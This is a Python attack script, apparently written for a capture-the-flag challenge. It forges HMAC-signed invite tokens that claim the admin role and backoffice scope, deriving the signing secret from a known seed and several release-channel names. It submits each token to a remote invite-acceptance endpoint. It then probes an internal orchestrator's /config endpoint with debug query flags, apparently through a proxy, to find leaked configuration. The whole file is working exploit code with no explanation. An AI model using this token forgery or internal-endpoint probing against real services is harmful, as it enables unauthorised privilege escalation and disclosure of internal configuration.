import sys,time,json,hashlib,hmac,base64,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
B="http://20.207.193.56:8796"
PART="renderer-preview-seed"; SEED="c33cf4a323e5043fd359e84015fa9fa3"
OP=token("operator")
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def make_invite_ch(payload, ch):
    secret=hashlib.sha256(f"{PART}:{ch}:{SEED}".encode()).hexdigest()
    c=json.dumps(payload,separators=(",",":"),sort_keys=True)
    mac=hmac.new(secret.encode(), c.encode(), hashlib.sha256).hexdigest()
    return b64u(c.encode())+"."+mac
def post_invite(tok, xrel=None):
    hdr={"Content-Type":"application/json"}
    if xrel: hdr["X-Release"]=xrel
    req=urllib.request.Request(B+"/api/invite/accept", data=json.dumps({"token":tok}).encode(), headers=hdr)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, dict(r.getheaders()), r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, dict(e.getheaders()), e.read().decode(errors="replace")
    except Exception as e: return -1, {}, str(e)
now=int(time.time())
print("== release channel override tests ==", flush=True)
for ch in ["continuum-2026.12-ga","continuum-2026.12-preview","continuum-2026.12-internal","continuum-2026.12-canary","continuum-2026.12-dev"]:
    p={"email":"agent72@example.com","role":"admin","scope":"backoffice","exp":now+3600}
    tok=make_invite_ch(p, ch)
    st,h,body=post_invite(tok, xrel=ch)
    print("ch",ch,"with hdr ->",st,body[:100],flush=True); time.sleep(0.7)
    st,h,body=post_invite(tok, xrel=None)
    print("ch",ch,"no hdr   ->",st,body[:100],flush=True); time.sleep(0.7)
print("== /config query flags ==", flush=True)
base=probe("http://orchestrator:9000/config", OP)[1]
for q in ["debug=1","verbose=1","full=1","all=1","internal=1","preview=1","raw=1","format=json","details=1","extended=1"]:
    st,b=probe("http://orchestrator:9000/config?"+q, OP)
    if b.strip()!=base.strip(): print("CFGQ DIFF",q,st,len(b),b[:200],flush=True)
    time.sleep(0.5)
print("DONE")
